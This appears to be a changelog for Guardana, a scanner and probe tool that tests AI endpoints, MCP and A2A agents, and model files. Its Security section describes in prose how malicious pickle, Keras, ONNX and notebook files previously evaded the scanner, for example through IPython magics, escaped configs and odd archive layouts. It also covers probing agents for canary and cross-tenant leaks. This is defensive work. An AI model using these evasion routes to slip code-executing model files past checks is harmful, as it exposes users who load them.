- **`guardana scan --write-baseline` and `guardana probe --mcp … --write-mcp-pin` refuse `--output` with exit `3` before anything runs.** They write no report. A `--write-baseline` naming the scanned file, `--profile` or a `--rules` file is refused with exit `3`. A baseline or pin that cannot be written produces an error with exit `3` instead of a traceback.
- **A failed installed `--format` or Guardana redaction keeps an unwritable `--output` file and its sidecar with a warning.** A writable file is still removed. The message no longer says it held an earlier run.
- **`guardana probe` refuses `--write-mcp-pin`, `--mcp-pin`, `--mcp-token-env` and `--allow-exec` without `--mcp`, with exit `3`.** It already refused `--mcp-registry-entry` the same way. Before, a chat probe accepted and ignored those flags and exited `0`, so no pin was written or compared.
- **A `guardana recipe run` refusal turns every earlier report it may rewrite red, and never rewrites a file the recipe names.** A recipe that names its own `guardana-artifact.json` as an input keeps that marker and any other file it reads, rewrites the earlier `junit.xml` and `report.txt` as refused, removes the earlier `run.json`, and says so on stderr; before, the whole earlier artifact stayed green and only exit `3` reported the refusal. An invalid recipe no longer rewrites a file in its earlier artifact that it names: every string it holds counts as a path it may read. A recipe that does not parse at all leaves the artifact untouched and warns that it still holds an earlier run's files.
- **Pins, locks, corpora and native traces are written whole or not at all.** `probe --write-mcp-pin`, `guardana pack lock`, `guardana recipe lock`, `rule test --write-corpus` and `analyze-trace --write-trace` write through a temporary file beside the destination and a rename, so a write that fails part-way leaves the earlier file as it was; before, an approved pin or lock could be left truncated. A pack lock, recipe lock or corpus that cannot be written exits `3` with an error instead of a traceback.
- **`guardana run migrate` to another `--output` brings the exchanges the run records.** It copies the run's `<stem>.exchanges.jsonl` beside the new file first, refuses with exit `3` and writes nothing when different exchanges are already there, keeps identical ones, and warns when the original sidecar is missing or does not match its recorded digest. Before, the copy recorded a digest whose sidecar stayed beside the original.
- **`scripts/release.py` holds a final release to its candidate.** A final `X.Y.Z` cut after `vX.Y.ZrcN` is refused when `docs/generated/api-surface.json` differs at all from that candidate's, whatever the changelog says; the fix is another candidate. A final release with a major version of 1 or more is refused, in `--dry-run` too and before the gate, while `docs/compatibility.md` still states the project is pre-1.0, and the message names the line. A final release whose version has candidate tags, none of which is the nearest tag behind `HEAD`, is refused rather than left uncompared.
- **The generated rule catalog shows each rule's target kind and maturity**, as `FEATURES.md` says it does. On the documentation site, wide code blocks and tables scroll inside their own box with a visible scrollbar and an edge shadow, and long code in a heading wraps inside the column.
- **Documentation that named a flag, an outcome or a step wrongly.** `docs/safe-testing.md` and `docs/product-status.md` named a `--max-cost` flag that does not exist, and `docs/threat-model.md` an `--allow-side-effects` flag; they now name the real budget flags, exit `6` and `--allow-destructive`, and `safe-testing.md` lists the full MCP request inventory. A new test reads every `guardana` and `guardana-collector` command line in `README.md`, `FEATURES.md` and `docs/`, and every flag named alone, against the commands themselves. `docs/usage-scan.md` showed `guardana scan . || echo …`, which turns a failed gate into exit `0` in CI; the example now keeps the exit status. The regression workflow in `docs/integrations.md` runs the published image instead of assuming an installed CLI. `docs/deployment.md` stops the collector before a migration, keeps a key's scope and environment when rotating it, restores the dump it names and checks it reads first, and schedules `retention apply`, since a policy alone deletes nothing. The Python rule example in `docs/writing-rules.md` checks the `FileReader` protocol rather than one target class, so a third-party file target is not skipped silently. `docs/install.md` starts with PyPI and says how to install a release candidate. `docs/recipe-local-scan.md` creates the accepted run its `diff` reads. `docs/privacy.md` says an admitted package can open its own connections. The pages that build a `Verifier` or a target say which imported names sit outside the supported surface. `docs/index.md` opens with an ordered start and one table of what each outcome means and how it gates.
- **The landing page's examples are copyable and complete on a phone.** Shell and YAML examples use `#` comments, the CI example is a complete workflow on `actions/checkout@v7`, the scan demo marks its three findings as a sample of twelve and quotes the full summary line, commands wrap rather than hide their arguments at phone width, Rules stays in the phone header, and the faint text colour meets 4.5:1 contrast in both themes. The hero states the release candidate and beta status with a link to product status, and offers the offline starter.
- **The `guardana-cli` and `guardana-server` package pages on PyPI** name every verb and the first commands, and state that the collector is beta. The `guardana-rules` page names its build-time and runtime checks and links the generated rule summary, instead of listing three of its rule families.
- **The custom-rule example and the landing page no longer say Guardana ships no rule for tenant isolation.** `guardana.tenancy.*` checks whether another tenant's seeded data reaches a reply; the example's goal now says Acme's own rule covers its refusal policy. The landing page's runtime rule count says recorded runs support checks only where exchanges were captured, its agent tile says what a tool double does, and `docs/safe-testing.md` says staging evidence holds for production only as far as the model, system prompt and tool manifest match, instead of saying a staging verdict transfers.
- **`guardana recipe lock` no longer leaves a console-script wrapper out of a distribution's source pin by its name alone.** A wrapper is left out only while it is run by the environment's interpreter and holds exactly what pip, uv or pypa/installer generate for its declared entry point, so an edited `bin/<script>` now moves the pin; locks made from unmodified wrappers keep their pins. Windows `.exe` launchers are pinned by their content, so a Windows lock covering one moves once, and again whenever the installer or the environment changes.
- **Every command that writes a report refuses an `--output` that would replace or remove a file it reads**, with exit `3` before anything is sent, naming the flag or profile key: `guardana probe`'s `--profile`, `--rules` (each rule file of a directory included), `--system-prompt-file`, `--fixtures` and each tenant's adapter, `--adapter`, `--mcp-pin` and `--mcp-registry-entry`, and for `scan`, `probe`, `grade`, `analyze-trace`, `import-observations` and `recipe run` every file the profile names under `rules.paths`, `contracts:`, `calibrations:` or a judge's or guard's `adapter`; `analyze-trace` also checks each contract inside a `--contract` directory, and `scan` refuses an `--output` that is a file it scanned, other than an earlier saved run. `scan --write-baseline` and `baseline create --output` also refuse `.guardanaignore`, rule files read from a directory, and any scanned file that does not read as a baseline; writing the documented baseline again over itself still works.
- **`guardana probe` given flags of another target names every conflicting flag in one refusal**, and its advice no longer leads to a second refusal.
- **A probe whose kept exchanges cannot be written no longer saves a run that claims their digest.** It removes the part-written sidecar, rewrites the saved run with `exchanges: null`, or removes the run when that fails, and still exits `3`.
- **Baselines are written whole.** `baseline create`, `baseline update` and `scan --write-baseline` write through a temporary file and a rename, so an approved baseline survives a write that fails part-way, and `baseline create` and `baseline update` exit `3` with an error instead of a traceback when the file cannot be written.
- **Fixed negative token counts disabling token ceilings.** Negative counts reported by a provider were added to the sum, so `--max-input-tokens`/`--max-output-tokens` never fired. The saved run recorded negative usage that failed the run document's own schema. A negative count is now read as not reported, so a token ceiling that depends on it stops the run as an exhausted budget (exit `6`).
- **Fixed unrecorded applicability hook exceptions and applicability checks on excluded rules.** A third-party rule whose `not_applicable_to` raised was run without a record of the hook failure, while a hook returning a wrong type was already an error. A raising hook is now recorded as an error in the run and the plan at stage `applicability`, so the default `fail_on_error` makes the run indeterminate. Only rules the profile selects are asked, so an excluded rule no longer makes a run indeterminate through its hook.
- **Non-regular files named `*.keras` are now reported as not scanned: inconclusive, a coverage shortfall, with exit code `2`.** A FIFO or other non-regular file named `*.keras` previously blocked `guardana scan` indefinitely because the Keras reader opened it as a ZIP archive before checking that it was a regular file. A FIFO named `*.h5` was already refused.
- **ONNX walk performance and limits.** Repeated metadata keys rebuilt the joined value on every repeat (a 33 MB file took about 75 s and 1.9 GB), and the metadata size limit was never applied; values are now joined once, and metadata past the limit marks the walk partial. The fixed budget of 1,000,000 fields reported a large honest graph as "not scanned"; the budget now grows with file size between 1,000,000 and 8,000,000 fields. Varints are now decoded without a position query per byte, making large graph walks faster.
- **Collector envelope validation and dashboard severity handling.** The collector previously accepted values outside its published envelope schema, including severity `banana` or lowercase severities, confidence 7.5 or NaN, and negative counts; the dashboard then ranked unknown severity as CRITICAL and displayed "No findings yet." beside non-zero totals. Such submissions are now refused with `422` naming each invalid value, earlier stored data still reads back, and the dashboard never ranks unknown severity worst.

### Security

Advisories: [GHSA-px38-84fv-v2cm](https://github.com/guardana/guardana/security/advisories/GHSA-px38-84fv-v2cm) (detection) and [GHSA-pqw8-6rh4-x77c](https://github.com/guardana/guardana/security/advisories/GHSA-pqw8-6rh4-x77c) (redaction).

- **`pickle_opcode` reads legacy tar checkpoints as both tar archives and pickle streams.** Reading a legacy checkpoint with no `ustar` magic only as a plain pickle stream left the members `torch.load` unpickles unread and could produce a clean scan. Every model file the rule reads that `tarfile` opens as a tar, other than a zip, is now read both as a tar and as a stream. An archive member `pickle.load` would read is still read as a stream when it is shaped like an archive. A member named by several links is read once for each way it is judged, rather than once per link.
- **Directory scans record symlinked files whose targets lie outside the scanned directory as unread sources.** Reading such a link graded a file outside the artifact and could report on it. The link is now recorded as a source the scan could not read (exit `2` under the default `fail_on_error`). A symlinked file whose target lies inside the scanned directory is read.
- **Recipe pins verify installed files and bytecode that Python loads in place of pinned sources.** If an installed file differs from its `RECORD`, or bytecode under `__pycache__/` that Python loads in place of a pinned source differs from what the source compiles to, the distribution is left unpinned with the reason. `recipe run` then refuses the moved pin. Existing lock digests do not change.
- **Editable installs that map packages into directories excluded from the tree pin are now unpinned.** An install whose `.pth` file or setuptools finder mapped packages into `build/`, `.venv/`, `*.egg-info/`, or another excluded directory was reported pinned, so `recipe run` accepted code edited there. Such an install is now unpinned with the reason, and `recipe run` refuses the moved pin. Lock digests of other installs do not change.
- **Notebook scanning now reads Python and shell commands run through supported IPython magics.** The notebook rule previously blanked every line starting with `%`. Code run through `%time`, `%timeit`, `%prun` and `%debug`, or the first line of `%%timeit`, `%%prun` and `%%debug`, and shell commands run through `%system` and `%sx` scanned clean while the same code without the magic produced a finding. These statements are now read as Python or shell escapes. `%%sx`, `%%system` and `%%!` cells are read as shell cells, and a shell cell magic is found on the first non-blank line.
- **The ONNX rule reads every graph a model carries.** It previously read external_data locations and operator domains only in the main graph's nodes and initializers. A path that reads outside the model's directory or a non-standard operator domain in a Constant attribute tensor, an If/Loop/Scan subgraph, a sparse initializer, a model-local function or a training graph could therefore scan clean. All of them are now walked.
- **The collector redacts evidence before storing it and gives each Bearer key one rate-limit allowance.** It previously stored submissions as received and served them back through `GET /findings`. This persisted recognisable secrets in evidence text from third-party senders that did not redact or agents older than 0.35.0 that let some token formats through. The collector now redacts recognisable secrets on ingest using the engine's patterns before storing submissions. Separately, a key spelled with `Bearer`, `bearer` or `BEARER` previously received three rate-limit allowances; it now receives one.
- **`pickle_opcode` reads pickle files the way the loaders that open them do.** It previously read some files differently from `pickle`, `torch.load`, `numpy.load` and `joblib.load`, so a file those loaders would import code from could scan clean. Affected cases included number arguments in forms CPython accepts; frames that end after their STOP or that a read crosses; protocol-0 lines without a final newline; pickles embedded in a joblib stream; legacy torch tar `storages` and `tensors` members; zip archives whose central directory is not where the end record says or whose entries disagree with their local headers; `.npz` files that begin with an empty-archive record; zips with bytes before them; a `.zip` that is really an NPY file or a pickle; members named by an Info-ZIP Unicode path or a compound suffix such as `.pkl.gz` or found only by their first bytes; and pickles compressed the way joblib writes them, on disk or inside an archive. Each now ends as a finding or as an unscanned result.
- **`keras_lambda` detects `Lambda` layers in escaped or dotted configs, unzipped Keras 3 directories and HDF5 files with other suffixes.** JSON escapes in an HDF5 model config and a dotted class name such as `layers.Lambda` hid the layer. An unzipped Keras 3 model directory (a `config.json` beside `metadata.json` or `model.weights.h5`) was not read, and an HDF5 model named `.bin`, `.model`, `.hdf`, `.weights` or `.tf` was not checked. A `.keras` file whose `config.json` is too deeply nested to read is now reported unscanned instead of failing the rule.
- **`notebook_payload` checks more shell commands and IPython magics in notebooks.** A pipe to a shell split across lines of a shell cell, `%alias` and `%alias_magic` definitions, `%run`, `%pip`, `%conda` and other magics, single-line automagic cells, `%rehashx`, `get_ipython()` calls that spell a shell command or a magic, `{…}` expressions in shell lines and magic arguments, cell magics in other languages and notebooks whose kernel is not Python were skipped or read as plain Python. The shell and Python parts are now checked, and what the rule cannot read is reported unscanned.
- **`saved_model_ops` reads `saved_model.pbtxt` and decodes `op` values as protobuf does, and both SavedModel files count toward model coverage.** TensorFlow loads the text form when there is no `.pb`.
- **The Python code rules read sources with a coding line or a byte-order mark, and resolve imports written as `__import__('…')`, `importlib.import_module('…')` or `getattr(module, '…')`.** These sources were previously skipped, and these calls were missed. A source the scanning interpreter cannot decode or parse is now reported unscanned instead of skipped.
- **`guardana probe` against an MCP server examines every page of `tools/list`.** Previously, only the first page was read, so a tool on a later page was neither inspected nor pinned. Pages are now followed up to 16 pages and 4 MiB. A listing that cannot be read to the end is reported incomplete.
- **Tool-call arguments that a provider returns as a JSON object are graded.** They were previously treated as empty, so a canary in them passed unseen. A single malformed call leaves its case inconclusive.
- **Redaction now covers overlapping matches, unclosed private-key blocks and text inside reply placeholders.** Overlapping matches left the rest of a longer credential visible, a private-key block without an END line was cut short, and a placeholder written into a reply shielded the text inside it. Collector replies the CLI prints are now redacted and stripped of control and format characters.
- **Recipe pins cover what a directory symlink resolves to.** Retargeting a directory symlink inside a pinned tree previously did not change its digest.
- **A rule that raises `SystemExit` is recorded as that rule's error.** With rules running concurrently, it previously disappeared and the run could pass.

## [1.0.0rc1] - 2026-10-05 — the first release candidate

### Fixed

- **Unhandled collector errors return HTTP 500 with `X-Content-Type-Options: nosniff` and a generic JSON body.** Exception text stays out of the response; the traceback goes to the collector log.
- **`/`, `/healthz` and `/readyz` answer `HEAD` with the status and headers of `GET` and no body.** A monitor using `HEAD /readyz` sees `503` when the collector is not ready. Routes that need a key still do not answer `HEAD`.
- **Unknown API key prefixes take the same digest and constant-time comparison as known prefixes with a wrong secret.** Both receive `unknown API key`, so response time no longer reveals whether a prefix exists.
- **`guardana probe` removes an earlier run and its `<stem>.exchanges.jsonl` sidecar when an installed `--format` or redaction fails.** It reports each removal on stderr, so old exchanges do not appear to belong to the failed run. A sidecar removal failure warns without changing the run's exit code.
- **`guardana rule test --write-corpus` counts artifact and trace samples under their own reason.** The corpus holds model replies only; these samples no longer count as rules with no single expectation. The exit code is unchanged.
- **`guardana recipe lock` never opens a non-regular file named by a distribution's `RECORD`.** The distribution stays `unpinned`, so a FIFO cannot stall the lock. Generated scripts are excluded only directly under that installation's `bin/` or `Scripts/`; same-named files elsewhere are hashed. Locks written for installations outside the running interpreter's `sysconfig` schemes now hash generated scripts, so `recipe run` reports drift until the lock is written again.
- **Adapter credential header checks treat `_` as `-` and withhold names ending in `apikey`.** Values from `apikey`, `X-ApiKey`, `api_key`, `X-API_KEY`, `access_token` and `Client_Secret` stay out of findings, recorded failures and kept exchanges.
- **Candidate releases get an exact image tag and a GitHub Release marked as a pre-release.** For `v1.0.0rc1`, the image tag is `1.0.0rc1`; `latest` and the moving `X.Y` tag stay on the current release. A release rerun keeps the first reference pack attachment, and both images pin `python:3.13-slim-bookworm` by digest.
- **Migration tests read 22 stored profiles from earlier releases.** They cover each release's `guardana init` profile and documentation examples that release loaded, including older `budgets`, `privacy`, `evaluators`, `plugins` and `trace` blocks. Examples that did not load are recorded with the reason and are not stored, whether the release refused them or the capture lacked a file they name.

## [0.41.0] - 2026-10-04 — 1.0 readiness

### Added

- **Rules for protocols a target does not speak are `not_applicable`.** `Target.speaks()` declares `chat`, `mcp` or `a2a`; its default `None` leaves the protocol unknown. A missing capability within a spoken protocol remains a coverage gap, and a rule demanded by id remains a `demanded_check` shortfall. A plain chat endpoint can therefore still be `indeterminate` under `probe --preset release`.
- **A profile can require acknowledged delivery with `delivery: {required: true}`.** An unacknowledged reporter or collector delivery exits `8` with the verdict printed for `scan`, `probe`, `analyze-trace` and `import-observations`; `monitor` counts unacknowledged alerts and can also exit `8`. Stopped runs keep `4`, `6` or `7`, and redaction failures keep `5`. The setting does not change the profile digest.
- **Profiles can declare `schema_version`.** An absent value means 1; invalid values and higher versions are refused. Writers omit the key at 1, and [`schemas/profile-v1.schema.json`](schemas/profile-v1.schema.json) describes accepted keys.
- **The conformance kit checks renderer and reporter output contracts.** `guardana.testing.assert_renderer_conforms(spec)` and `assert_reporter_conforms(spec, delivered=…, rejected=…, unreachable=…)` raise `OutputContractError`; the reporter check blocks network calls during `prepare` and checks every locator against every sample run. `guardana.core.testing` adds `sample_verifications()`, `receiver()` and `files_target(files)`. See [`docs/conformance-kit.md`](docs/conformance-kit.md).
- **All 58 built-in rules carry finding, clean and inconclusive samples.** `guardana rule test 'guardana.*'` runs them, and the generated rule summary counts them. A sample whose target cannot read a file is inconclusive.
- **Documents written by published releases from 0.2.0 through 0.40.0 are read by current tests.** These include runs, collector envelopes, profiles, pack manifests and locks, and datasets; `run migrate`, `load_verification` and `diff` read the runs. [`scripts/capture_historical_documents.py`](scripts/capture_historical_documents.py) produces them, and [`releases.json`](packages/guardana-core/tests/historical/releases.json) records their versions.
- **The collector envelope is published at [`schemas/collector-envelope-v8.schema.json`](schemas/collector-envelope-v8.schema.json).** A collector accepts versions from 2 through its own. It refuses a newer agent with `422` and names the versions it speaks; tests post stored older envelopes to migrated PostgreSQL and read them back.
- **Collector recovery procedures are exercised by tests.** They cover backup and restore, rollback and forward, project deletion, an older-schema upgrade and key rotation; [`docs/deployment.md`](docs/deployment.md) names the tests. `docs/maintainers/security-runbook.md` and [`scripts/check_repo_settings.py`](scripts/check_repo_settings.py) cover security procedures and their repository settings. No security runbook drill is recorded in `docs/maintainers/drills.md`.
- **Application measures have a generated page.** [`scripts/adopter_measure.py`](scripts/adopter_measure.py) and [`docs/generated/application-measures.md`](docs/generated/application-measures.md) report application coverage and the share of attempted checks reaching a supported verdict. Both remain "not measured" until two independent teams have rows.
- **The collector dashboard sends a Content-Security-Policy and `Referrer-Policy: no-referrer`.** Script and style allowances use SHA-256 hashes, and `frame-ancestors 'none'` blocks framing. Every collector response sends `X-Content-Type-Options: nosniff`; a test checks escaped dashboard values.
- **The supported surface and compatibility policy are published.** [`docs/generated/api-surface.json`](docs/generated/api-surface.json) records the Python, CLI, extension, output, locator, Action and environment surface and is checked on Python 3.11, 3.12 and 3.13. [`docs/compatibility.md`](docs/compatibility.md) states the 1.0 policy, and [`docs/generated/compatibility-matrix.md`](docs/generated/compatibility-matrix.md) records earlier releases. `scripts/release.py` refuses a release candidate with an unrecorded surface change.
- **[`examples/reference_pack`](examples/reference_pack) provides `guardana-reference-pack` 0.1.0.** It includes sampled YAML and Python rules, an evaluator, a conforming target, a taxonomy catalogue, `reference-summary`, `reference-file`, a schema-3 manifest and a committed lock. It uses the supported surface, runs in isolation in CI and is attached to the GitHub Release. It is not on PyPI yet.

### Changed

- **Pack locks pin evaluators and targets only when the pack's own distribution registers them.** `pack lock` refuses another distribution's registration; `pack lock --check` reports it `removed` and exits `1`. Duplicate target-class names across distributions are a load error naming both.
- **The collector client requires a JSON object with `status` equal to `ok`, an integer `stored` and a boolean `duplicate` to count a submission as delivered.** Any other 2xx response is a failed delivery, with or without `delivery.required`.
- **The reference webhook in `examples/output_pack` ignores `HTTP_PROXY` and `HTTPS_PROXY`.** [`docs/outputs.md`](docs/outputs.md) asks installed reporters to do the same. The built-in collector client still honors proxy variables.
- **Baseline `version` must be an integer of at least 1.** A boolean is refused; a missing value still means 1.
- **Unreadable MCP discovery documents now produce a visible result.** `guardana.mcp.discovery_target` declines on an unreadable document, `guardana.mcp.scope_breadth` declines on incomplete input, and `guardana.mcp.authorization_discovery` reports what came back or is inconclusive when nothing could be fetched.
- **`guardana.agent.mcp_server_manifest` accepts an approved manifest in code with `approved=`.** Its samples can show a clean comparison.
- **Principle 3 includes a collector or reporter named by `--reporter` among a run's destinations.**
- **MCP authorization discovery treats only `404` and `410` as a document that was never published.** Any other status of `400` or above is an unread document, and a later `404` no longer hides it: `guardana.mcp.scope_breadth`, `guardana.mcp.discovery_target` and `guardana.mcp.authorization_discovery` are inconclusive on a `429`, `5xx`, `401` or `403` where they were silent or reported "not published".
- **A reporter that claims a delivery the receiver never got fails the conformance kit.** `assert_reporter_conforms(..., receiver=)` requires one request at the receiver's accepting URL for each run the reporter called `delivered`.
- **With `delivery.required` and no `--reporter`, a run says so once on stderr.** The exit code is unchanged.
- **A collector answer of deeply nested JSON is a failed delivery, not a crash.** It no longer ends the run with exit `5`.
- **`guardana.core.testing.files_target` takes `source_read_limit=`, and `ScriptedMcpServer` takes `resource_metadata_status=` and `authorization_metadata_status=`.** Samples a target declines no longer write 16 MiB files.
- **`scripts/check_repo_settings.py` reports the tag ruleset present only when it restricts creating, updating and deleting `v*` tags and only maintainers or admins can bypass it.** `scripts/adopter_measure.py` refuses a run with an error that names no rule and a sheet that lists one run twice. `scripts/release.py` refuses a release whose reference pack changed without a new version.
- **The reference pack requires `guardana-core>=0.41`, and `release.yml` builds, attests and attaches it in its own job after the main publish.** A further job uploads it to PyPI.
- **A target speaks any protocol for which it declares a capability.** A pack target built on `EndpointTarget` that also declares `list_tools` runs the MCP rules, so `guardana.agent.mcp_server_manifest` still fails the gate on a drifted manifest; a seeded target speaks what its endpoint speaks.
- **Six rules that read Python identify files the scan could not read by name.** `guardana.supply_chain.code_execution`, `dependency_risk`, `hallucinated_package`, `insecure_transport`, `remote_code` and `guardana.training.dataset_integrity` record an unverified result and a coverage shortfall for it, so such a run is `indeterminate` even with `fail_on_error: false`.
- **A collector delivery counts only when the answer carries `status: "ok"`, an integer `stored` and a boolean `duplicate`.** A bare `{"status": "ok"}` from a health check or a proxy is not an acknowledgement; `guardana.core.testing.receiver()` answers the full form.
- **`assert_renderer_conforms` refuses a format that returns only whitespace, and `check_repo_settings.py` reads a tag ruleset nobody can bypass as ABSENT.**

### Changed — breaking

- **Older recipe locks can report protocol skip reasons as drift.** MCP and A2A rules on chat targets, and chat rules on MCP or A2A targets, change from `missing_capability` or `unsafe_mode` to `not_applicable`. Retake the lock with `guardana recipe lock`.
- **Calls using removed compatibility helpers can fail.** `check_pack` and `check_packs` given a flat set of ids now raise `TypeError`. `--no-plugins` remains deprecated until 2.0.
- **An unreadable MCP discovery document can make a run `inconclusive`.** Earlier runs could report nothing for that document.
- **`scan --write-baseline` and `probe --write-mcp-pin` refuse a collector `--reporter` with exit `3`.** Neither writes the run's report, so a collector named beside them received nothing before.

### Removed

- **`is_local_address` and flat-set support in `check_pack` and `check_packs` are removed after deprecation.**

## [0.40.0] - 2026-10-04 — installed outputs, saved-run export and pack schema 3

### Added

- **Installed packages can add formats for `--format` and reporters for `--reporter` through `guardana.renderers` and `guardana.reporters`.** The entry-point name becomes the output name; Guardana imports an output only when selected, so other runs neither import nor record it. Selection happens before sending and exits `3` for an unknown or reserved name, a name claimed by two distributions, plugin trust refusal, or a load failure. See [installed outputs](docs/outputs.md).
- **Installed outputs receive the saved run after Guardana's second redaction pass.** Stop messages are never handed over. Reporters get every run-description text field redacted for secrets again, keep names and identifiers, redact the target address at `redacted` mode as the collector's source is, and never get kept exchanges. If Guardana's redaction fails or encounters a type it cannot read, the output is not called and the command exits `5` as a Guardana defect; `GUARDANA_DEBUG=1` prints the traceback.
- **A reporter prints one stable delivery line on every path.** Its form is `delivery: <status> — <name> to <destination>[ (HTTP <code>, <n> attempts)][: <detail>]`, with status `delivered`, `rejected`, `unreachable`, `not_sent` or `unknown`; the prefix and status words are stable. A raised error, no valid status, a run past 30 seconds, or `delivered` without a 2xx acknowledgement becomes `unknown`. URL destinations show only `scheme://host[:port]`, whatever the reporter gave.
- **An installed output failure can exit `8`, with the verdict printed when `8` replaces its code.** This covers a format that raises or returns no text, writing nothing, or a reporter with `unknown` delivery. Exit `8` replaces `0`, `1` or `2`; stopped runs keep `4`, `6` or `7`, and a receiver that refuses or does not answer keeps the verdict's code. A failed format removes an earlier file at `--output` and says nothing was forwarded when `--reporter` names the collector.
- **`guardana.core.verify.load_verification(path)` reads a saved run of any schema back as a `Verification` with its recorded gate.** This lets a saved run be exported without sending anything. `guardana.core.output` holds the output contract, versioned by `OUTPUT_API_VERSION = 1`.
- **`examples/output_pack` ships as an independently installed package with `acme-table` and `acme-webhook`.** The former exports every outcome as CSV with formula cells neutralised; the latter sends Standard Webhooks. Its suite verifies every delivery with the specification's reference verifier, `standardwebhooks` 1.1.0, a test-only dependency.
- **Pack manifest schema 3 and pack lock schema 3 support declared and pinned outputs.** See [`pack-manifest-v3.schema.json`](schemas/pack-manifest-v3.schema.json) and [`pack-lock-v3.schema.json`](schemas/pack-lock-v3.schema.json). A manifest declares `provides.renderers`, `provides.reporters` and an `output_api` range; a lock pins outputs by name. They use schema 3 only when an output is declared or pinned; otherwise manifests and locks stay schema 2.
- **`guardana doctor` lists installed formats and reporters without importing them.** It shows which are imported only when selected, refused if selected, or never selectable, and warns when two distributions install the same output name.

### Changed

- **`--format` accepts installed format names on `scan`, `probe`, `grade` and `analyze-trace`, while `--reporter` accepts `<name>://<locator>` for installed reporters.** `monitor` and `import-observations` refuse `<name>://` with exit `3`, including a mistyped scheme such as `htps://`. `scan --write-baseline` and `probe --write-mcp-pin` refuse installed outputs.
- **`pack validate` and `pack lock` exit `2` before reading a manifest if an installed output fails plugin trust, fails to load, or has a name claimed by two distributions.** A lock pins only outputs registered by the pack's own distribution. If another distribution now registers a declared output, `pack lock --check` marks it `removed` with exit `1`; `pack lock` names that distribution and refuses to write with exit `2`.
- **A pack manifest or lock that declares or pins an output uses schema 3.** Guardana 0.39 refuses it, so upgrade before using those files. Manifests and locks without outputs are unchanged.
- **`--safety passive` is documented as sending nothing.** `passive` impact covers files, traces and saved runs. Any request to a live target, including a manifest read, is `active`, as every built-in endpoint rule already declares.

## [0.39.0] - 2026-10-04 — MCP and A2A probes with explicit coverage and saved stops

### Changed — breaking

- **An MCP server that fails to answer or fails part-way stops the run with `stopped_by: target_unavailable` and exit `4`.** The run saves what was graded. This covers refused connections, failed lookups, timeouts, resets, closed stdio output, `401`, `403` or `407` with a `--mcp-token-env` token, `404`, `408`, `425`, `429`, `5xx`, and a non-JSON-RPC `2xx`. Discovery documents never stop a run; another `4xx` remains a rule error and is sent once.
- **An MCP server that rejects an agreed revision mid-run stops the run with `stopped_by: target_changed` and exit `4`.** A `-32022` after the revision was settled triggers the stop, so one run cannot hold evidence from two revisions.
- **A legacy MCP server that answers `initialize` with a revision other than `2025-11-25` shares no revision with Guardana.** For an answer such as `2025-06-18`, authorization checks are inconclusive, the manifest check reports an error, and no revision is recorded.
- **Guardana tries one `initialize` when `server/discover` lists no legacy revision.** `guardana.mcp.session_binding` grades sessions when the server accepts it and is inconclusive when the answer cannot be settled. Guardana sends `notifications/initialized` after each accepted `initialize` followed by a request. MCP rules declare more requests, so `plan probe --mcp` shows higher ceilings.
- **`Sender` in `guardana.core.target` no longer takes `alongside` or `discovery`.** Discovery documents use a separate `discovery_sender` (`DiscoverySender`). `McpServerTarget(url, sender=...)` without `discovery_sender=` raises `ValueError`; pass the same `ScriptedMcpServer` as both, or use `guardana.core.target.send` for the built-in pinned client.
- **The MCP discovery guard checks the embedded IPv4 address before every address check.** This covers IPv4-mapped, IPv4-compatible, NAT64 (`64:ff9b::/96`) and 6to4 (`2002::/16`) forms. A NAT64 form of a global address is accepted; 6to4 and NAT64 forms of inside or cloud metadata addresses are refused. NAT64 local-use (`64:ff9b:1::/48`) and Teredo (`2001::/32`) are always refused.
- **`guardana.mcp.authorization_discovery` fires when authorization-server metadata has a missing or mismatched `issuer`.** The value must be identical to the issuer the document was fetched for; clients must not use a document that fails this check.
- **Runs use schema `17` ([`run-v17.schema.json`](schemas/run-v17.schema.json)).** It records the `not_offered` skip reason and the `target_changed` stop. Schema-16 runs migrate on read; 0.38 refuses schema `17`, so upgrade readers before opening new runs.
- **`probe --mcp COMMAND` without `--allow-exec` now exits `3`.** This is an invalid configuration rather than exit `5`. An `--a2a` URL whose path is neither the origin nor a card URL ending in `.json` is also refused with exit `3`.

### Added

- **A rule can raise `NotOffered` from `guardana.core.rule` when the target lacks what it examines.** The run records a `not_offered` skip and the human report names it in the summary. `fail_on_skipped` and `--preset release` refuse this coverage gap; `guardana rule test` reports it as its own outcome.
- **`guardana.mcp.task_identity` checks task listings and task-id patterns without a credential.** It sends one `tasks/list` and fires when tasks are visible or ids on a server without authentication follow a pattern. An empty listing on a gated server gets one operator listing. A server that declares no tasks and treats `tasks/list` as unknown is skipped `not_offered`.
- **`guardana.mcp.registry_entry` checks a locally supplied registry `server.json`.** With `--mcp-registry-entry FILE` on `probe` or `plan probe`, it compares the server URL with `remotes` and the reported version with `version`. Guardana reads the entry from a local file and never fetches it.
- **`probe --a2a URL` and `plan probe --a2a` examine A2A v1 agents through read-only JSON-RPC requests.** `--a2a-token-env` and `--a2a-other-token-env` supply credentials only to the named origin. The checks read the agent card, `GetTask`, `ListTasks` and `GetExtendedAgentCard` through `guardana.a2a.agent_card`, `guardana.a2a.caller_identity` and `guardana.a2a.task_visibility`. Guardana sends neither `SendMessage` nor `CancelTask`; card signatures are not verified.
- **`ScriptedA2aAgent` in `guardana.core.testing` doubles an A2A agent in tests.** It serves the same testing role for A2A as `ScriptedMcpServer` does for MCP.
- **A conformance suite checks MCP and A2A support against servers built on the protocol owners' SDKs.** It uses `mcp` 2.3.0 and `a2a-sdk` 1.2.1 for MCP `2025-11-25` and `2026-07-28` and A2A v1. The SDKs belong to the dev-only `conformance` dependency group; no shipped module imports them.

### Changed

- **`guardana.core.target.is_local_address` is deprecated and emits a `DeprecationWarning`.** It is scheduled for removal before 1.0. `McpAuthorizationView.server_is_local` reports locality from the addresses reached during a run.
- **`guardana.mcp.session_binding` treats a session sampling stopped by an error as inconclusive.** It no longer claims the server issues no session id in that case, and it quotes no part of a session id.
- **MCP stdio requests use increasing ids and handle late replies.** A timed-out `server/discover` leaves the stream usable, replies to ids nobody awaits are discarded, and Guardana answers a server's `ping`.
- **`Verifier` reads the target's secrets again after the run.** Session ids and task ids handed out during the run are withheld from `run.json`.
- **MCP and A2A credential failure messages name the matching token option.** They point to `--mcp-token-env` or `--a2a-token-env` when a credential is refused.

## [0.38.0] - 2026-10-03 — a guarded application and honest outcomes

### Changed — breaking

- **`guardana scan` exits `2` when a path holds no file.** This includes an empty directory or one whose files are all excluded; an ignore file alone does not count. The run records `empty_target` under every preset, including `release` and `ci`, where it previously exited `0`. `plan scan` exits `3`, and `guardana.testing.assert_secure` raises with the shortfall in its message.
